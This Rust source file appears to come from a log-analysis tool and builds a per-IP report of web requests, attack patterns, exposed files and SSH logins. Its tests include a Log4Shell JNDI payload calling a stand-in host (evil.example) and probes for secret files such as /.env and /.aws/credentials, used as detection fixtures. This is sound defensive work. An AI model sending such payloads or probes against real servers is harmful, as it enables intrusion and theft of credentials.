//! `--about ADDRESS`: everything one address did, for when a finding names it.

use crate::detect::Place;
use crate::web::{exploit, full_of, probe};
use crate::{At, Files, Line, auth, clean, time};
use kindware_core::baseline::fnv1a;
use std::collections::{BTreeMap, BTreeSet, HashSet};
use std::fmt::Write;

/// Paths kept, and shown.
const MAX_GOT: usize = 5_000;
const SHOWN: usize = 25;
const MAX_ASKED: usize = 1_000_000;
/// Places kept for one row; only attacks in one private folder can have several.
const MAX_PLACES: usize = 50;

struct Got {
    n: u64,
    /// Different paths, when it is a folder.
    paths: HashSet<u64>,
    places: BTreeSet<Place>,
    at: At,
    sizes: (u64, u64),
}

#[derive(Default)]
pub struct About {
    ip: String,
    first: Option<i64>,
    last: Option<i64>,
    /// 2xx, 3xx, 4xx, 5xx.
    answers: [u64; 4],
    asked: HashSet<u64>,
    /// What got a 2xx answer, by whether it is an ordinary path, then method and place, and
    /// by log when the lines do not name the host. A private folder is one place.
    got: BTreeMap<(bool, String, u32), Got>,
    more: u64,
    exploits: BTreeMap<&'static str, u64>,
    refused: u64,
    names: HashSet<u64>,
    /// The port of the connection counted last.
    connection: Option<u16>,
    logins: Vec<String>,
}

impl std::fmt::Debug for About {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "About({})", self.ip)
    }
}

impl About {
    /// `ip` in the spelling of `formats::address`.
    pub fn new(ip: &str) -> About {
        About {
            ip: ip.to_string(),
            ..About::default()
        }
    }

    /// `log`: as for `detect::Detector::add`.
    pub fn add(&mut self, line: &Line, at: At, log: u32) {
        let ip = match line {
            Line::Web(e) => &e.ip,
            Line::Ssh(
                auth::Event::Failed { ip, .. }
                | auth::Event::GaveUp { ip, .. }
                | auth::Event::Accepted { ip, .. },
            ) => ip,
            Line::Other(_) | Line::Unknown => return,
        };
        if *ip != self.ip {
            return;
        }
        if let Some(t) = line.time() {
            self.first = Some(self.first.map_or(t, |f| f.min(t)));
            self.last = Some(self.last.map_or(t, |f| f.max(t)));
        }
        match line {
            Line::Web(e) => self.web(e, at, log),
            Line::Ssh(e) => self.ssh(e, at),
            Line::Other(_) | Line::Unknown => {}
        }
    }

    fn web(&mut self, e: &crate::formats::Entry, at: At, log: u32) {
        let i = match e.status {
            0..300 => 0,
            300..400 => 1,
            400..500 => 2,
            _ => 3,
        };
        self.answers[i] += 1;
        let full = full_of(&e.path);
        let route = full.split(['?', '#']).next().unwrap_or("");
        if self.asked.len() < MAX_ASKED {
            self.asked.insert(fnv1a(&format!("{}{route}", e.host)));
        }
        let label = exploit(&full);
        if let Some(l) = label {
            *self.exploits.entry(l).or_default() += 1;
        }
        if i != 0 {
            return;
        }
        // the text of an attack is never repeated
        let probed = probe(route);
        let place = probed.as_ref().map_or(route, |p| p.group.as_str());
        let in_path = exploit(route).is_some();
        let found = match label {
            Some(l) => Place::attacked(&e.host, log, if in_path { "" } else { route }, l),
            None => Place::new(&e.host, log, place, None),
        };
        let shown = match label {
            Some(l) if in_path => format!("{} ({l} in the path)", e.host),
            Some(l) => format!("{}{} (with {l})", e.host, clean(place, 100)),
            None => format!("{}{}", e.host, clean(place, 100)),
        };
        let ordinary = label.is_none() && probed.is_none();
        let log = if e.host.is_empty() { log } else { 0 };
        let key = (
            ordinary,
            format!("{:<4} {shown}", clean(&e.method, 10)),
            log,
        );
        if self.got.len() >= MAX_GOT && !self.got.contains_key(&key) {
            self.more += 1;
            return;
        }
        let size = e.size.unwrap_or(0);
        let g = self.got.entry(key).or_insert(Got {
            n: 0,
            paths: HashSet::new(),
            places: BTreeSet::new(),
            at,
            sizes: (size, size),
        });
        g.n += 1;
        if g.places.len() < MAX_PLACES {
            g.places.insert(found);
        }
        if g.paths.len() < MAX_ASKED {
            g.paths.insert(fnv1a(route));
        }
        g.sizes = (g.sizes.0.min(size), g.sizes.1.max(size));
    }

    fn ssh(&mut self, e: &auth::Event, at: At) {
        match e {
            auth::Event::Failed {
                port, user, times, ..
            } => {
                // the line before it, "Invalid user", was the same attempt
                let known = self.connection.take() == Some(*port);
                self.refused += u64::from(*times) - u64::from(known);
                self.names.insert(*user);
            }
            auth::Event::GaveUp { port, user, .. } => {
                if self.connection != Some(*port) {
                    self.refused += 1;
                    self.names.insert(*user);
                }
                self.connection = Some(*port);
            }
            auth::Event::Accepted {
                user, method, time, ..
            } => {
                if self.logins.len() < 1000 {
                    self.logins.push(format!(
                        "user {user} with {method} at {} (line {})",
                        time::show(*time),
                        at.line
                    ));
                }
            }
        }
    }

    /// The report, as plain text. What the serious findings are about comes first.
    pub fn text(&self, files: &Files, reported: &BTreeSet<Place>) -> String {
        let mut s = String::new();
        let (Some(first), Some(last)) = (self.first, self.last) else {
            return format!("{} is not in these logs.\n", self.ip);
        };
        let _ = writeln!(s, "{}", self.ip);
        let _ = writeln!(s, "  {} to {}", time::show(first), time::show(last));
        let all: u64 = self.answers.iter().sum();
        if all > 0 {
            let [ok, moved, refused, failed] = self.answers;
            let _ = writeln!(
                s,
                "\nWeb: {all} requests for {} different paths: {ok} answered, {moved} redirected, {refused} refused, {failed} server errors",
                self.asked.len()
            );
            for (label, n) in &self.exploits {
                let _ = writeln!(s, "  {n} with an attack pattern: {label}");
            }
            if !self.got.is_empty() {
                let _ = writeln!(s, "\n  What it got (2xx). `!` marks what logsift reports:");
            }
            let mut rows: Vec<(bool, &String, &Got)> = self
                .got
                .iter()
                .map(|((_, what, _), g)| (g.places.is_disjoint(reported), what, g))
                .collect();
            // keeps the order within: probes first, then ordinary pages
            rows.sort_by_key(|(quiet, ..)| *quiet);
            for (quiet, what, g) in rows.into_iter().take(SHOWN) {
                let size = match g.sizes {
                    (a, b) if a == b => format!("{a} bytes"),
                    (a, b) => format!("{a} to {b} bytes"),
                };
                let mark = if quiet { ' ' } else { '!' };
                let many = match g.paths.len() {
                    1 => String::new(),
                    n => format!(" ({n} files)"),
                };
                let at = files.short(g.at);
                let _ = writeln!(s, "  {mark} {:>4}x {what}{many}  {size}, {at}", g.n);
            }
            let left = self.got.len().saturating_sub(SHOWN);
            if left > 0 || self.more > 0 {
                let _ = writeln!(s, "  and {} more", left as u64 + self.more);
            }
        }
        if self.refused > 0 || !self.logins.is_empty() {
            let _ = writeln!(
                s,
                "\nSSH: {} refused attempts with {} different user names, {} logins",
                self.refused,
                self.names.len(),
                self.logins.len()
            );
            for l in self.logins.iter().take(SHOWN) {
                let _ = writeln!(s, "  logged in: {l}");
            }
            if self.logins.len() > SHOWN {
                let _ = writeln!(s, "  and {} more", self.logins.len() - SHOWN);
            }
        }
        s
    }
}

#[cfg(test)]
mod tests {
    use crate::{Analyzer, Limits, time::Clock};

    fn about(ip: &str, lines: &[&str]) -> String {
        let mut a = Analyzer::new(Limits::default(), Clock::fixed(2026), None);
        a.about(ip);
        a.file("x.log");
        lines.iter().for_each(|l| a.feed(l));
        let (r, files) = a.finish();
        r.about.unwrap().text(&files, &r.reported)
    }

    #[test]
    fn what_one_address_did() {
        let lines = [
            "203.0.113.9 - - [19/Dec/2026:10:00:00 +0000] \"GET /about HTTP/1.1\" 200 10",
            "203.0.113.9 - - [19/Dec/2026:10:00:01 +0000] \"GET /.env HTTP/1.1\" 200 77",
            "203.0.113.9 - - [19/Dec/2026:10:00:02 +0000] \"GET /.env HTTP/1.1\" 200 79",
            "203.0.113.9 - - [19/Dec/2026:10:00:03 +0000] \"GET /?q=${jndi:ldap://evil.example/a} HTTP/1.1\" 200 5",
            "203.0.113.9 - - [19/Dec/2026:10:00:03 +0000] \"GET /.git/HEAD HTTP/1.1\" 200 21",
            "203.0.113.9 - - [19/Dec/2026:10:00:03 +0000] \"GET /.git/index HTTP/1.1\" 200 990",
            "203.0.113.9 - - [19/Dec/2026:10:00:04 +0000] \"GET /nothing HTTP/1.1\" 404 5",
            "198.51.100.1 - - [19/Dec/2026:10:00:05 +0000] \"GET /other HTTP/1.1\" 200 5",
            "Dec 19 10:01:00 h sshd[1]: Invalid user secretname from 203.0.113.9 port 7",
            "Dec 19 10:01:01 h sshd[1]: Failed password for invalid user secretname from 203.0.113.9 port 7 ssh2",
            "Dec 19 10:01:02 h sshd[1]: Failed password for root from 203.0.113.9 port 8 ssh2",
            "Dec 19 10:02:00 h sshd[1]: Accepted password for bob from 203.0.113.9 port 9 ssh2",
        ];
        let t = about("203.0.113.9", &lines);
        for want in [
            "2026-12-19 10:00:00 UTC to 2026-12-19 10:02:00 UTC",
            "7 requests for 6 different paths: 6 answered, 0 redirected, 1 refused",
            "!    2x GET  /.env  77 to 79 bytes, x.log line 2",
            "!    2x GET  /.git/ (2 files)  21 to 990 bytes, x.log line 5",
            "1 with an attack pattern: jndi-lookup",
            "2 refused attempts with 2 different user names, 1 logins",
            "user bob with password at 2026-12-19 10:02:00 UTC (line 12)",
        ] {
            assert!(t.contains(want), "{want} missing:\n{t}");
        }
        assert!(t.find("/.env") < t.find("/about"), "findings first:\n{t}");
        for never in ["evil", "secretname", "/other"] {
            assert!(!t.contains(never), "{never}:\n{t}");
        }
        assert!(about("192.0.2.1", &lines).contains("not in these logs"));
        assert!(t.contains("!    1x GET  / (with jndi-lookup)"), "{t}");
    }

    #[test]
    fn only_the_site_that_leaks_is_marked() {
        let mut a = Analyzer::new(Limits::default(), Clock::fixed(2026), None);
        a.about("203.0.113.9");
        let line = |host: &str, path: &str, size: u64| {
            format!(
                "{host}203.0.113.9 - - [19/Dec/2026:10:00:00 +0000] \"GET {path} HTTP/1.1\" 200 {size}"
            )
        };
        // the shop leaks; the app gives its page to every address; the third log has both
        a.file("shop.log");
        a.feed(&line("", "/.env", 41));
        a.feed(&line("", "/about.html", 2114));
        let probes = ["/.env", "/.git/HEAD", "/dump.sql", "/.aws/credentials"];
        a.file("app.log");
        probes.iter().for_each(|p| a.feed(&line("", p, 1813)));
        a.file("both.log");
        a.feed(&line("shop.test:80 ", "/.env", 41));
        for p in probes {
            a.feed(&line("app.test:80 ", p, 1813));
        }
        let (r, files) = a.finish();
        let t = r.about.unwrap().text(&files, &r.reported);
        let marked: Vec<&str> = t.lines().filter(|l| l.starts_with("  !")).collect();
        assert_eq!(
            marked,
            [
                "  !    1x GET  /.env  41 bytes, shop.log line 1",
                "  !    1x GET  shop.test/.env  41 bytes, both.log line 1",
            ],
            "{t}"
        );
        assert!(
            t.contains("       1x GET  /.env  1813 bytes, app.log line 1"),
            "{t}"
        );
    }
}
